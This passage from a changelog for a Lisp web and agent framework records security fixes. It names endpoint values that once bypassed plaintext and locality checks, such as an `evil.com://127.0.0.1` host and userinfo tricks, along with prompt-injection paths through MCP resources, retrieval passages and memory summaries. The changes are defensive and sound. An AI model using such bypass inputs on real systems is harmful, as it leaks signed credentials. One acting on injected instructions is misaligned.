  decision declined to answer because the host was a name.
  **The verdict the configuration check already reached is now carried to the send instead of
  being recomputed there**, so no name is resolved on the send path.
  **Six senders record it**, each in a slot with no initarg, recomputed on every initialization:
  `hermes/blob`'s `s3-store` records `s3-endpoint-approved-local`, and hermes's providers record
  `twilio-api-base-approved-local`, `sendgrid-endpoint-approved-local`,
  `telegram-api-base-approved-local`, `facebook-graph-base-approved-local` and
  `stripe-api-base-approved-local`. The last three arrived with #1106, which brought those
  backends under the same URL check.
  **The approval is the approved HOST, not a boolean**, and it exempts a request only when it
  equals that request's host. As a boolean it said only that something had been approved, which is
  not a statement about the request being sent: a verdict recorded for one host and read while
  another was in the slot would have exempted a request to a host nothing had approved.
  **No exported function takes it.** It was `:approved-local`, a keyword on `make-request` and on
  `proxy-arguments`, both exported, so any caller could assert an approval for any host and have a
  plaintext request to a public host sent with no proxy and an `Authorization` header — the same
  door that removing the `s3-store` initarg closed, one layer down. The approval is now an
  unexported variable bound around the send by the six senders that hold a verdict, and the
  exported surface cannot express one: neither `proxy-arguments` nor `make-request` accepts the
  keyword, and passing it to either signals.
  **None of the six slots has an initarg, and each is recomputed on every initialization.** The
  value is a verdict the framework reached. `s3-store` is exported, so while it had an initarg
  `(make-instance 'hermes/blob:s3-store :endpoint "public.example:80" :secure nil :path-style t
  :endpoint-approved-local "public.example" ...)` sent signed requests to a public host in
  plaintext with no proxy — the leak the slot exists to prevent. Recomputing also means a
  `reinitialize-instance` that moves the endpoint cannot leave the old verdict behind.
  **A refused `reinitialize-instance` now leaves a provider exactly as it was** (#1129) — every
  slot is put back, not only the URL and the recorded verdict, because the same call can carry
  other initargs and they are assigned before the URL is checked. The endpoint and API base checks moved from
  `shared-initialize :after` to `:around`; previously the error was signalled with the refused URL
  already stored, and a caller that handled it and carried on sent the credential there.
  **A subclass that gives the slot its own `:initform` is checked too.** The check reads the
  slot's own value, so the URL it judges is the one the object ends up with; working out the value
  that *would* be in effect missed a subclass default, because on a fresh instance there is no
  initarg, the slot is not yet bound, and the superclass's constant is not what the slot will
  hold.
  **The verdict is about the endpoint, not about how plaintext was chosen.** It is recomputed
  from the endpoint the store actually has, so a `:secure nil` passed in code is exempted too
  when its endpoint is local, even though that path does not check locality in order to refuse
  anything. A plaintext store whose endpoint is **not** local records no approval and keeps
  whatever proxy is configured.
  **A request exempted on a recorded approval no longer follows redirects.** dexador follows a
  redirect to a different host by recursing with the same arguments and the same headers, so a
  `307` from the approved host to `http://public.example/` was fetched with `:proxy nil` **and
  with the `Authorization` header built for the approved host**: the credential left the machine,
  not merely the proxy being skipped. A `3xx` is now the response for such a request.
  **A request exempted by an IP address or by `localhost` still follows redirects** with the
  budget it asked for. That is the rule every caller of this client gets, following a redirect to
  a local server is documented and tested behaviour, and suppressing it there broke the client's
  own redirect test. This entry first said the suppression applied to every exempted request,
  including one exempted by an IP address; that was written before the change was narrowed and
  was not true of what shipped. The general hazard — dexador carrying headers across a cross-host
  redirect for any request — is #1139.
  **An app that deliberately proxied plaintext requests to a local store named by DNS will see
  them stop going through the proxy**, which is the same consequence the entry above describes
  for addresses.
- **hermes/blob: an S3 endpoint that carries a user name or password is now refused when the
  store is made** (#1089). `MNEMOSYNE_S3_ENDPOINT` values such as `user:pw@host` or
  `[::1]@host` signal `blob-configuration-error`. An app that put userinfo in that variable has
  to move it: S3 credentials belong in `MNEMOSYNE_S3_ACCESS_KEY` and
  `MNEMOSYNE_S3_SECRET_KEY`.
  **Why it is refused rather than ignored.** dexador connects to the host *after* the `@`, so
  such an endpoint sent this store's SigV4-signed requests, and any session token, to that host
  while the setting appeared to name another. With `MNEMOSYNE_S3_SECURE=false` it also defeated
  the check added in #970: the endpoint's host was read by a parser of hermes's own, which
  returned the bracketed IPv6 userinfo as the host and allowed plaintext to a public host. The
  endpoint is now read with `quri`, the parser dexador itself uses, **out of the URL the request
  is built from**, so the check and the request agree about where the bytes are going.
- **hermes/blob: a plaintext S3 store must now use path-style addressing** (#1089).
  `MNEMOSYNE_S3_SECURE=false` additionally requires `MNEMOSYNE_S3_PATH_STYLE=true`, or
  `blob-configuration-error` names it. In virtual-host style the request does not go to the
  endpoint at all: the host is `BUCKET.ENDPOINT`, a different DNS name, so the check added in
  #970 approved `127.0.0.1` while the request went to `bkt.127.0.0.1`, and the same for
  `10.1.2.3`, `localhost` and a Compose service name. Whoever controls the resolver or the search
  domain chooses where such a name points, and nothing in hermes can speak for it. A local S3
  double such as MinIO wants path-style anyway. **https is unaffected** and keeps virtual-host
  style, which is what AWS expects, and `:secure nil` passed in code remains an unchecked
  deliberate choice, as #124 settled.
- **hermes/blob: surrounding whitespace in `MNEMOSYNE_S3_ENDPOINT` is trimmed before the value is
  stored** (#1089). The checks used to trim a copy while the store kept the raw string, so
  `" 127.0.0.1:9000"` passed every check and then built request URLs with a space in them: it
  failed safe, but at the first upload rather than at boot. Whitespace *inside* an endpoint is
  still refused.
- **hermes/blob: an S3 endpoint must now be a bare host with an optional port** (#1089).
  `MNEMOSYNE_S3_ENDPOINT` is refused when it contains `://`, `/`, `?`, `#`, `@` or whitespace, or
  is empty. Values such as `localhost:9000`, `127.0.0.1:9000`, `minio:9000` and
  `s3.amazonaws.com` are unaffected. (`[::1]:9000` was listed here as unaffected, and **#1106
  refuses it**: a URL built from a bracketed IPv6 address cannot be connected to, so it was never
  a working endpoint. See that entry.)
  **Two shapes that used to be accepted no longer are, and neither ever worked.** An endpoint
  carrying its own scheme, such as `http://127.0.0.1:9000`, produced the request URL
  `http://http://127.0.0.1:9000/...`, whose host is `http`; it is now refused instead of
  silently mangled. An endpoint such as `evil.com://127.0.0.1` passed the check added above as
  loopback while the request went to `evil.com`, because the check read the endpoint and not the
  URL built from it. A **bare IPv6 address** without brackets, such as `::1`, is also not a
  working endpoint and is now reported as such: the request URL `http://::1/...` has the host `:`
  and the port 1. **The advice this entry used to give — write it with brackets, as
  `[::1]:9000` — was wrong, and #1106 refuses that spelling too**: quri hands usocket the host
  with its brackets attached and no such name exists, so the connection is never attempted. Use a
  name that resolves to the address, or an IPv4 address.

- **mnemosyne/conn: a Postgres connect gives up after 10 seconds, and an optional statement
  timeout** (#959). `connect` and `make-pool` take `:connect-timeout`, in seconds, defaulting to
  `*postgres-connect-timeout-seconds*` (10), and `:statement-timeout`, in milliseconds,
  defaulting to `*postgres-statement-timeout-ms*` (NIL).
  - A connect that is not finished in time, TCP connect through authentication, signals
    `db-connect-timeout` (a `db-error`, with `db-connect-timeout-host`, `-port` and
    `-seconds`). Before, a server that did not answer held the caller for about 127 s on Linux,
    or forever if it accepted the TCP connection and sent nothing, and held a pool slot for that
    long. A pooled connect that times out frees its slot at once. **This is a new default:** an
    app whose Postgres connects take longer than 10 s passes a larger `:connect-timeout`, or
    NIL for no limit.
  - `:statement-timeout` sets `statement_timeout` on each new connection, and a pool sets it
    again after its reset, which runs `RESET ALL`. A statement the server cancels for it
    signals `db-statement-timeout` (a `db-error`), from `exec`, `query` and `map-query`.
  - `mnemosyne/docs/user-guide.md` describes both, and the server-side fallback
    `ALTER ROLE ... SET statement_timeout`.
- **hermes/blob: `MNEMOSYNE_S3_SECURE=false` is refused unless the endpoint is local, and an
  empty `MNEMOSYNE_S3_SESSION_TOKEN` is now no token** (#124).
  - `make-s3-store` refuses `MNEMOSYNE_S3_SECURE=false` when `MNEMOSYNE_S3_ENDPOINT` is not a
    loopback, private or link-local address, signalling `blob-configuration-error`. Before, that
    one variable put a store still aimed at the default `s3.amazonaws.com` on plain http, sending
    its signed requests and any session token across the internet in the clear. `localhost`, an
    address in those ranges, and a name that resolves only to such addresses (a Docker Compose
    service name, say) are all accepted. **An app that set `MNEMOSYNE_S3_SECURE=false` against a
    public endpoint now fails to start** and should either point the endpoint at its local double
    or, if plaintext to that endpoint is really meant, pass `:secure nil` in code, which is not
    checked.
  - An empty `MNEMOSYNE_S3_SESSION_TOKEN` is now no token, where it used to be sent as an empty
    one.
- **hermes/facebook: `facebook-page-health` answers `:missing-permission`, with the missing
  scopes, where it answered `:reconnect`** (#978). A Page token that `debug_token` says is valid,
  and is for the right Page, but lacks a scope in the new `+facebook-required-scopes+`
  (`pages_manage_posts`), used to be `:reconnect`. It is now `:missing-permission`, and the
  missing scope names are a third value. An app that shows "reconnect" for `:reconnect` shows it
  for `:missing-permission` too, and can name the permission. The statuses are the exported type
  `facebook-page-status`, documented value by value.
- **A page that writes `hyperion/notice:notice-region` shows htmx error responses that it used
  to drop** (#980). htmx 2 does not swap a 4xx or 5xx response, so an error answer to an htmx
  request showed the user nothing. The region's script now adds the response's notices to the
  region, or a fixed message when it has none (`:notice/failed`), `:notice/unreachable` when the
  request failed without a response (`htmx:sendError`), and `:notice/timeout` when it timed out
  (`htmx:timeout`). A page without the region is unchanged. Before adding the region, check what
  the app's error responses say, because users will now read them. An element whose error responses
  the app handles itself takes `data-hyperion-notices="off"`; `(notice-region :htmx-errors nil)`
  turns the htmx handling off, and the script then only makes Dismiss work. The script does not act on a response the app already swaps, through
  `htmx.config.responseHandling` or its own `htmx:beforeSwap` listener.
- **`mnemosyne/migrate:migrate` logs each applied migration at DEBUG and one INFO line per
  call** (#1046). The per-migration line `"migrate: applied"` (with `id`, `description` and `ms`)
  is now DEBUG, as is `"migrate: applying"`. A call that had migrations to apply ends with one
  INFO line, `"migrate: finished"`, with `pending`, `applied` and `ms` for the whole call, and
  `failed` naming the migration that signalled when one did. A call with nothing to apply logs
  nothing at INFO, as before. An app that searches its logs at INFO for `"migrate: applied"`
  should search for `"migrate: finished"` instead, or log `mnemosyne/migrate` at DEBUG.

- **A turn run with an observer now asks `anthropic` and `openai-compatible` providers for a
  stream** (#984), so that it can emit `:text-delta` events. The completion, the events and the
  usage are the same as before. An OpenAI-compatible request that streams also sends
  `stream_options: {"include_usage": true}`, because the server otherwise reports no token
  counts. A server that refuses either returns an error the turn reports as before. To keep the
  old request for such a server, define `praxeon/llm:supports-streaming-p` to return `NIL` for
  a subclass of `openai-compatible`; that also means a cancel cannot stop a call in progress.
- **`hyperion/logging:wrap`'s "request start" line logs the query's parameter names, not the
  raw query string** (#1007). The line is written at DEBUG, and `wrap` runs outside every
  middleware an app adds, so with DEBUG on, every query string, with any token or personal data
  in it, went into the log, and an app could not stop it.
  - The `query` field is gone. The line has `query-keys` instead: the parameter names in the order
    they first appear, each once, at most 20, each cut to 40 characters, such as `(page q)`.
  - A part with no value is usually a token, so it is never named, and the line counts such
    parts as `bare-parts`. That is a part with no `=`, as in `/reset?3f9a…`, or one whose value
    is empty or only `=` signs, as in `?abc123secret=` or a base64 token with its padding.
  - A query whose names have a malformed `%` escape or are not UTF-8 is logged as
    `query-keys=unparsed`, with no text from it.
  - Log tooling that searched for `query` should search for `query-keys`.
  - No setting brings the raw query back.
- **`praxeon/ceiling:make-ed25519-verifier` refuses a key that is not an Ed25519 public key**,
  including NIL (part of #67). Before, a key that failed to load made a verifier that refused
  every grant as "signature does not verify", so the fault looked like forged grants. Now the
  call signals an error when the verifier is made. `praxeon/ceiling:*clock*`, a function
  returning a universal time, is what a grant's expiry is checked against; it defaults to
  `get-universal-time`. `praxeon/web:make-app` binds it to its own `:clock` around
  `POST /embed/session` and around each turn, so the ledger's `:at` stamps use the app's clock
  too. A `:sessions` table passed to `make-app` must be made with the same `:clock`, or
  `make-app` signals an error. A JSON turn whose grant expires while it waits is answered 401,
  not 500, so the client mints a new grant.

- **praxeon/web: the chat page's message and poll routes now work from a cursor, and the
  page's own message comes back through the poll** (part of #67). A page built on `make-app`'s
  routes, rather than on its `GET /`, has to change:
  - `GET /api/progress` takes `after`, the index of the first transcript item the page has not
    shown, and returns the items from there plus an out-of-band `<input id="px-cursor">` holding
    the next index. Without `after` it returns no items and the newest index. `GET /` renders the
    field and sends it with each poll (`hx-include="#px-cursor"`).
  - `POST /api/message` from the page returns an empty body and the header `HX-Trigger: px-poll`.
    It no longer returns the user's bubble; the poll returns it, so every tab on the conversation
    shows it. The page's poll runs on `px-poll` as well as on its timer.
  - The JSON path (`Accept: application/json`) still answers `{"reply": ...}`. Its turns now
    appear on a page open on the same conversation, and count towards its token total.
- **`hyperion/http:json` signals instead of returning `"{}"` for a value that is not a property
  list** (#1041). An argument that is not a list, such as a string, a number or a vector, signals
  a `type-error`. A property list with an odd number of elements, whose last key has no value,
  signals an error; before, that key was written with `null`. A caller that passed the wrong
  value used to store an empty or partial object without any error, and now gets one. A property
  list, including the empty list, encodes as before.

- **`scripts/build-desktop-app.lisp` stops, instead of warning and exiting 0, when the bundle
  needs hyperion-view or a library the runtime links against and it is missing** (#956). For an
  app that loads `hyperion/desktop`, a `hyperion/hyperion-view/hyperion-view(.exe)` that was not
  built now ends the build with exit code 3, naming the file and the command that builds it
  (`hyperion/hyperion-view/build.sh`, or `build.ps1` on Windows). On macOS the same happens for a
  library the SBCL runtime links against that is not on the build machine; it was printed as
  `MISSING`, and when the runtime could not be patched (an `install_name_tool` or `codesign`
  error) none of those libraries was carried and the build said "continuing UNPATCHED" and
  exited 0; each is now named and refused. A build that deliberately does not carry them passes
  **`--allow-missing-natives`**: it warns, goes on, and the build's summary line names what is
  missing.
  - An app that does not load `hyperion/desktop`, such as a console tool, needs no launcher, so
    a missing hyperion-view does not stop its build. The macOS runtime-linked libraries above
    still apply to it.
  - Such an app also **no longer gets hyperion-view copied into its bundle** when hyperion-view
    is built: the build says "no launcher carried -- this image does not load
    hyperion/desktop".
  - The tree's lazily loaded libraries (libuv, mbedTLS, libgit2) and its SQLite already stopped
    the build when missing, and still do, with no option to go on without them.
- **`scripts/build-libuv.lisp` rebuilds a libuv built from another release instead of keeping
  it** (#977). It reused any `vendor/libuv/lib` library that existed, so after `libuv.pin` moved
  (1.52.1 to 1.53.0 in train 77) a checkout kept the old build, said "already built" and exited 0,
  and bundles carried the old release. It now writes `vendor/libuv/BUILT-FROM` with the version
  and sha256 it built from, and reuses a library only when that stamp names the pin. **The first
  run after updating rebuilds libuv once on every checkout**, because no existing build has a
  stamp, so it needs the C toolchain build-libuv already requires. The stamp's format is shared
  with `build-sqlite.lisp`'s, in `scripts/built-from.lisp`.
- **`cons --strict` refuses a target it cannot check, instead of running it and exiting 0**
  (#960). `--strict` judges only what a target loads with `:load` or `:test`. A target whose work
  is `:eval`, `:call` or `:sh` with neither -- for example an `:eval` that calls
  `asdf:load-system` -- ran with nothing checked. A target with `:sh` is not judged either,
  whatever else it has: cons runs `:sh` in place of the target's `:load` and `:test`, so
  `(x :load "app" :sh (...))` never loaded `app`. Under `--strict` such a target now exits 1
  before running, naming it and why, and a `:steps` target names each such step once. Give the
  target a `:load` clause naming the systems it builds and put the shell work in a target of its
  own, or run it without `--strict`.
  - A strict load (`cons/run:load-system-strictly` with `:force-own`) whose root holds none of the
    systems it loads now signals an error naming the root, instead of loading everything with
    its warnings muffled. Under `--strict` each `:load` entry is loaded this way, so **a `:load`
    list that names a library from outside the project, such as `:load ("swank" "app")`, is now
    refused**. Load the library through the project's own system instead (add it to that
    system's `:depends-on`), or keep it in a target run without `--strict`.
  - A `:steps` cycle is refused with the cycle named, with or without `--strict`; it used to
    recurse until the stack ran out.
  - Without `--strict`, nothing else changes.
- **`bootstrap.lisp` no longer overwrites a source-registry drop-in that names another
  checkout; it stops with exit code 3 before building anything** (#955). Bootstrap writes
  `50-ouranos.conf` under the user's `common-lisp/source-registry.conf.d/`, which every Lisp
  process the user runs reads. It used to rewrite the file on every run, so bootstrapping a
  second checkout (a scratch clone pinned to an older Ouranos, or a worktree) silently moved
  every other process on the machine to that checkout. Now:
  - When the drop-in names another checkout that still exists, bootstrap prints both paths
    and the command for each way forward on the current OS, and exits 3. The drop-in is left
    byte for byte as it was. A drop-in that is not a single `(:tree "...")` form is refused
    the same way.
  - `OURANOS_BOOTSTRAP_LOCAL=1` builds this checkout without reading or writing the drop-in.
    Bootstrap sets `CL_SOURCE_REGISTRY` to `<checkout>//:` (`//;` on Windows) for itself and
    the child processes it starts, and prints that value to set in each shell that should use
    this checkout.
  - `OURANOS_BOOTSTRAP_FORCE=1` rewrites the drop-in to name this checkout, as bootstrap used
    to do. Each switch is on only when its value is exactly `1`.
  - A drop-in naming a checkout that no longer exists is still rewritten, with a line saying
    which path it replaced, so moving a clone still needs only a second bootstrap.

  A script or CI job that bootstraps a second checkout on a machine that already has one
  (for example an app's scratch build of an older Ouranos) sets `OURANOS_BOOTSTRAP_LOCAL=1`,
  and then `CL_SOURCE_REGISTRY` for the steps after bootstrap. A machine with one checkout,
  and a fresh CI runner, need no change. The decision is in `scripts/source-registry.lisp`.
- **`aion/log:exception` no longer writes the condition's report or the backtrace's frame
  arguments, by default** (#1013). Both can hold outside data: a database driver's report can
  quote row values, and a frame's arguments can hold a request body, and `hyperion/logging:wrap`
  logs every error that escapes a route this way, at ERROR.
  - **What it writes now.** Its line has `error-type`, the condition's fully qualified type such
    as `COMMON-LISP::SIMPLE-ERROR`, and `backtrace`, the names of up to 40 frames with no
    arguments. The `error` field is gone. Log tooling that searched for `error` should search for
    `error-type`.
  - **The old detail is a development setting.** `aion/log:*log-condition-details*`, NIL by
    default, brings back the report as `error` and the frames' arguments. The `:debug` level does
    not turn it on.
  - **Other log lines with a report.** These now carry the condition's type through the new
    `aion/log:condition-type` instead of its report:
    - `hyperion/server-uv`'s eight error and debug lines that had `:condition` (for example "server-uv: handler signalled"), and its "a loop could not be closed" line, whose `:error` became `:condition`;
    - `praxeon`'s "llm request failed" lines, whose `:error` became `:condition`.

- **MCP resources and retrieval passages are untrusted by default, so in a prompt they refuse
  `:requires-user-intent` means for the turn** (#907, after #906). `praxeon/mcp:add-resource` and
  `praxeon/retrieval:passage->ctx-item` put outside content into an agent's context with nothing
  marking it, so text in a resource or a document could steer a spending or writing means. Now:
  - `add-resource` takes `:untrusted`, default T, and sets the context item's `untrusted`. For a
    server the app fully controls, pass `:untrusted nil`, as to `grant-tools`.
  - `make-corpus` takes `:untrusted`, default T, read by `corpus-untrusted`. Every passage a
    retrieve function returns (`retrieve`, `retrieve-similar`, `retrieve-hybrid`,
    `retrieve-exact`, `retrieve-keyword`, `retrieve-whole`) has `passage-untrusted`, copied from
    its corpus, and `passage->ctx-item` copies it to the item. `passage->ctx-item` takes
    `:untrusted` to override it.
  - `register-corpus-search` registers its means with `:untrusted` set to the corpus's
    `corpus-untrusted`, so after a search of an untrusted corpus a `:requires-user-intent` means
    is refused for the rest of the turn.
  - **An app whose agent has `:requires-user-intent` means and uses resources or corpora of its
    own documents** passes `:untrusted nil` to `add-resource` or `make-corpus` for those, or its
    spending and writing means are refused once such an item is in the prompt or the agent has
    searched.

- **hyperion/server: an app that loads `hyperion/server-uv` is served by it, and `:uv` gets 2
  workers from every entry point** (#710). Before, `default-server` took Woo or Hunchentoot
  over `:uv` whenever a Clack handler was loaded too, so an app could serve on Hunchentoot
  without knowing it. Now:
  - `default-server` prefers `:uv` when `hyperion/server-uv` is loaded and libuv itself loads.
    When libuv does not load, it skips `:uv` and takes the next loaded backend. It returns a
    second value saying why, `:requested`, `:preferred` or `:libuv-unavailable`, and a third,
    libuv's error message, when `:uv` was skipped. An app that logs its choice can log these.
  - `HYPERION_SERVER`, when set, still decides, as before.
  - `start` and `serve-forever` give `:uv` 2 workers when `:workers` is not given, as
    `hyperion/desktop:run-app` (#472) and `hyperion/dev:serve` (#432) already did. The number
    is the new `hyperion/server:default-workers`. Pass `:workers nil` to run handlers on the
    loop thread as before. Handlers on more than one thread must not share one database
    connection: see `hyperion/db-connection:wrap-connection`.
  - **To keep Hunchentoot**, set `HYPERION_SERVER=hunchentoot`, pass
    `:server :hunchentoot`, or do not load `hyperion/server-uv`.
  - An app that chose `:uv` by hand (`HYPERION_SERVER`, else `:uv` when
    `aion/uv:library-path` loads, else Hunchentoot) can call `default-server` instead.

- **praxeon/claude-code: the hook replaces a large search output with lines copied from it,
  not with a list of facts a model wrote** (#465). #454's check refused nearly every list the
  second model wrote, because the model rewrote line numbers and invented paths. Now:
  - for `rg` and `grep` output that names a file on every line, the matches are grouped by file
    with a count per file and the first five lines of each, and no model is called;
  - otherwise the second model answers only with ranges of line numbers (`select_lines`, at most
    40, no other field allowed), and the hook copies those lines in the output's order, cut to
    `PRAXEON_CC_SUMMARY_BUDGET`, with `[praxeon-claude-code: N lines omitted]` for each gap;
  - every line the hook writes itself starts with `[praxeon-claude-code: `, and the header says
    `lines selected by ...` instead of `a summary of ... written by ...`;
  - the log line gains `method` (`grouped` or `selected`); the refusal reasons are now `empty`,
    `over-budget` and `too-little-smaller`, and `unsupported` is gone.

  Removed from `praxeon/claude-code/hook`: `check-summary`, `unsupported-tokens`,
  `validate-facts`, `facts-spec`, and the generic `summarize`, which is now `select-lines` and
  returns `(from . to)` pairs. `decide` takes `:group nil` to skip the grouping. The rules for
  what the hook never replaces are unchanged. This raises how often a replacement is accepted;
  it does not change which outputs are eligible, and on the maintainer's sessions #454 found
  none of 38 large outputs eligible. `praxeon/scripts/claude-code-trials.lisp` measures it, and
  calls no model unless `PRAXEON_CC_TRIALS=run` is set. Rebuild `bin/praxeon-claude-code` to get
  it.
- **praxeon/actor: `:taint-scope :conversation` works for an app that rebuilds the agent from a
  text transcript, and warns when it cannot tell** (#948). Before, `:conversation` looked only
  for untrusted tool calls in the history, so a history rebuilt from text, which has none,
  made it behave like `:turn` without saying so. Now:
  - The agent records the conversation's taint in the new slot `agent-conversation-taint`:
    `:untrusted` once the agent has read untrusted content, `:delegated` when the only such
    content is a task a coordinating agent gave it, `:clean` from a first turn until either,
    `nil` when not recorded. `make-agent` takes `:conversation-taint`; any other value signals
    an error when the agent runs a turn.
  - **An app that stores text transcripts** stores this value with each transcript and passes it
    to `make-agent` when it rebuilds the agent.
  - Under `:conversation`, an agent with earlier turns, no tool calls in them and nothing recorded
    is treated as untrusted. Praxeon records `:untrusted`, logs it once for that agent, and
    signals the warning `praxeon/actor:conversation-taint-unrecorded`, whose message names the
    fix. Muffling the warning does not make the turn trusted.
  - Once an agent records `:untrusted` or `:delegated`, it stays untrusted under `:conversation`
    even if the app removes the untrusted call from the history. To start over, set the slot to
    `:clean` and remove the untrusted calls from the history too.
  - `untrusted-window-predicate` reads the recorded value too, so an observer agrees with the turn.
  - **`:conversation` now refuses more than before:** a sub-agent given a task by
    `register-agent-as-means` records `:delegated`, because the task is another model's text and
    stays in its history. Under `:conversation`, the sub-agent's later turns are untrusted, so a
    spending means is refused in them. The delegated turn itself is treated as before, except
    when the app rebuilds the sub-agent partway through that turn and passes `:delegated` back:
    the rebuilt turn is then untrusted too, which refuses more, not less.
    `:delegated` is kept apart from `:untrusted` so that delegating to the same sub-agent again
    does not make the coordinator untrusted; the coordinator is marked only when the sub-agent
    read untrusted content, as before. A coordinator that delegated after its own turn had
    become untrusted leaves the sub-agent recording `:untrusted`, because that task was written
    after the coordinator read untrusted content, so a later delegation to it marks the
    coordinator.
- **hyperion/i18n: `load-dictionary` and `make-json-source` signal `empty-dictionary` when
  their directory holds no locale files** (#294). `make-json-source` calls `load-dictionary`,
  so everything below applies to both. Before, a wrong, missing or empty directory returned a
  dictionary with no locales, and every string rendered as its `[section/key]` marker. The
  condition's message gives the absolute directory searched, says when it does not exist, when
  the path given was relative and what it was resolved against, and when the path lacks its
  trailing slash. Both also warn `default-locale-not-loaded` when the `:default` locale has no
  file, and still return the dictionary. An app that relied on an empty dictionary
  can build one with `make-dictionary` and an empty hash table.

- **praxeon/retrieval and praxeon/memory-db on SQLite: similarity search works at real corpus
  sizes, and the stored embeddings change form** (#425). A SQLite store kept each embedding as
  text and parsed every one on every search, so at width 1024 `retrieve-similar` took about a
  second over 2,400 chunks and exhausted a 4 GB heap at 10,000, and memory-db's
  `recall-similar` took 3.7 s over 5,000 observations and exhausted the heap at 20,000. Now:
  - the embedding is stored as single floats in a BLOB (`praxeon/llm:vector-octets`), the
    precision pgvector stores. The schema declares it `:binary`; a table made before keeps its
    `TEXT` declaration, which SQLite does not enforce;
  - **`ensure-schema` re-encodes a store's existing text embeddings in place**, keeping every
    fingerprint and deriver, so nothing is embedded again and no chunk becomes pending. It first
    checks with one cheap query, outside any transaction, whether any text embedding is left, so
    an open with nothing to do takes no write lock. Then it rewrites 500 rows per transaction,
    so another process's writes wait for one batch at most, not for the whole table. Readers
    accept both forms, so a store half re-encoded when a process stopped still opens, and the
    next `ensure-schema` carries on. A row whose text cannot be converted (malformed, or a
    number a single float cannot hold) is left as text and counted in the log. An app that opens
    its stores without `:ensure t` keeps working on the text form until it runs `ensure-schema`;
  - on SQLite the search reads candidates one at a time, through the new
    `mnemosyne/conn:map-query` and `mnemosyne/query:map-fetch`, which prepare SQLite queries
    unbuffered, and keeps the nearest as it goes. On Postgres `map-query` reads every row at
    execute, as `query` does. Measured at width 1024 on one Linux laptop: `retrieve-similar`
    20 ms at 2,400 chunks, 84 ms at 10,000, 424 ms at 50,000; `recall-similar` 8 ms at 1,000
    observations, 44 ms at 5,000, 176 ms at 20,000;
  - a stored embedding that cannot be compared with the query, because it has another number
    of dimensions (an embedder change in memory-db), is malformed, or gives a distance that is
    not finite, is left out of the result and counted in a warning, instead of failing the
    search or taking a place among the nearest. `praxeon/llm:vector-octets` refuses NaN, the
    infinities and numbers above `most-positive-single-float`;
  - **rankings can differ from Postgres between near-ties.** Distances on SQLite are summed in
    double precision in Lisp; pgvector computes its own way. Two chunks whose distances differ by
    about 1e-7 or less may come back in either order on the two backends, and re-encoding a
    store's text embeddings as single floats can move such a pair too.

  Also new: `mnemosyne/migrate:rewrite-sqlite-text-values`, which rewrites a SQLite column's
  text values through a function, idempotently, a batch per transaction; and in `praxeon/llm`,
  `vector-octets`, `decode-vector-octets`, `stored-vector`, `stored-distance`,
  `vector-text-octets`, and
  `make-nearest`, `nearest-offer` and `nearest-items` for keeping the k nearest during a scan.
  `praxeon/retrieval` now uses `praxeon/llm`'s `cosine-distance` and no longer keeps its own copy.

- **Observations derived from untrusted content are marked, taint the turn when they are in the
  prompt, and are not promoted by default** (#317, after #827). An observation distilled from a
  window that read a web page, or another means that returns outside content, could be carried
  into later prompts and into other conversations with nothing marking where it came from, and a
  model's summary can make an injected instruction read like the member's own wish. Now:
  - `praxeon/memory:provenance` has `untrusted` (`make-provenance … :untrusted t`), read by
    `observation-untrusted-p`. `condense` marks the condensed observation untrusted when any
    source is, in every store (`inherit-taint`).
  - `praxeon/observe:make-observer` takes `:untrusted-p`, a function of a window's messages.
    **By default any window holding a tool call or result is taken as untrusted**
    (`window-holds-a-tool-call-p`), since the observer cannot tell which tools return outside
    content; an app with an agent passes `(praxeon/actor:untrusted-window-predicate agent)`,
    which judges each call as the agent does (#827's `:untrusted` means), counts a call whose
    result became untrusted while it ran (a delegated agent that read a page or was given an
    untrusted item), and under `:taint-scope :conversation` takes every window after an
    untrusted read as untrusted.
  - **With the default predicate, nearly every observation of an agent that uses tools is
    untrusted, so once recalled into its context they hold or refuse its `:requires-user-intent`
    means on every turn.** The remedy is to pass `(praxeon/actor:untrusted-window-predicate
    agent)` as `:untrusted-p`. An observer of a sub-agent must pass the sub-agent's predicate:
    the default does not count a delegated task, which is the coordinating model's text, as
    untrusted. An app that wants untrusted observations out of a prompt altogether filters what
    it recalls with `observation-untrusted-p`; `recall` has no option for it, since that would
    change every store's protocol.
  - **A later window cannot launder an untrusted observation.** A proposal that replaces an
    untrusted observation, or repeats one word for word, is untrusted whatever its window
    (`apply-distillation`), and the observations the distiller is shown as already known are
    labelled when they came from untrusted content. A paraphrase is not caught; the label is what
    tells the model. A promoted fact carries its observation's mark.
  - **An untrusted observation is promoted to a fact about the subject only when the new
    `:promote-untrusted` allows it, on top of `:promote`**; it refuses by default. An app that
    promotes from conversations with tool calls gets no new subject facts from them until it
    passes one of the two functions.
  - `praxeon/context:ctx-item` has `untrusted`, set by `observation->ctx-item`.
    `praxeon/prompt:render-items` labels such an item `[note, from untrusted content]`.
  - **An agent whose assembled context holds an untrusted item treats its turn as untrusted**,
    under both taint scopes, so means declared `:requires-user-intent` are refused or held, as
    after a web read. This is stricter than the rule for a raw untrusted result, which `:turn`
    stops counting at the user's next message, on purpose: the item is a summary that hides its
    source.
  - `praxeon/memory-db` stores it in a new `untrusted` column (BOOLEAN), which `ensure-schema`
    adds to an existing table. **Rows written before read as trusted**, though nothing recorded
    whether they were. `(praxeon/memory-db:ensure-schema store :legacy-untrusted t)` marks every
    thread observation already in the table untrusted on the call that adds the column, and
    leaves facts about the subject alone; for a table that already has the column, the same is
    `UPDATE <table> SET untrusted = TRUE WHERE thread IS NOT NULL` (`= 1` on SQLite), run once.

- **aion/http-client: on Windows, `fetch-public`, `aion/oauth` sign-in and praxeon's
  `read-web-page` now work, and refuse a certificate Windows does not trust with a typed
  condition** (#536). Before, a pinned connection (`:connect-address`, which `fetch-public`
  always uses) signalled `pinned-connect-unsupported` on Windows, so none of them worked there.
  Now Windows connects only to the address `fetch-public` checked, does the TLS handshake with
  the URL's host name through `aion/tls`, and lets Windows decide whether to trust the server's
  certificate, with `CertGetCertificateChain` and `CertVerifyCertificateChainPolicy`: the same
  trust stores, automatic root download and Disallowed store that WinHTTP uses.
  - **What an app sees change on Windows.** `pinned-connect-unsupported` is no longer signalled,
    and code that handled it to hide a feature can stop. `praxeon/web-page:register-read-web-page`
    now registers the means without a Tavily key (`*fetch-available-p*` is true there).
  - **Refusals.** A refused certificate signals a subclass of the new
    `aion/http-client:certificate-rejected`, an `http-error`, with `certificate-rejected-host`,
    `-verdict` and `-code` (Windows' error code):
    - `certificate-expired`;
    - `certificate-untrusted-root`;
    - `certificate-name-mismatch`;
    - `certificate-revoked`, `certificate-revocation-unknown` and `certificate-distrusted`;
    - `certificate-chain-incomplete` and `certificate-wrong-usage`.
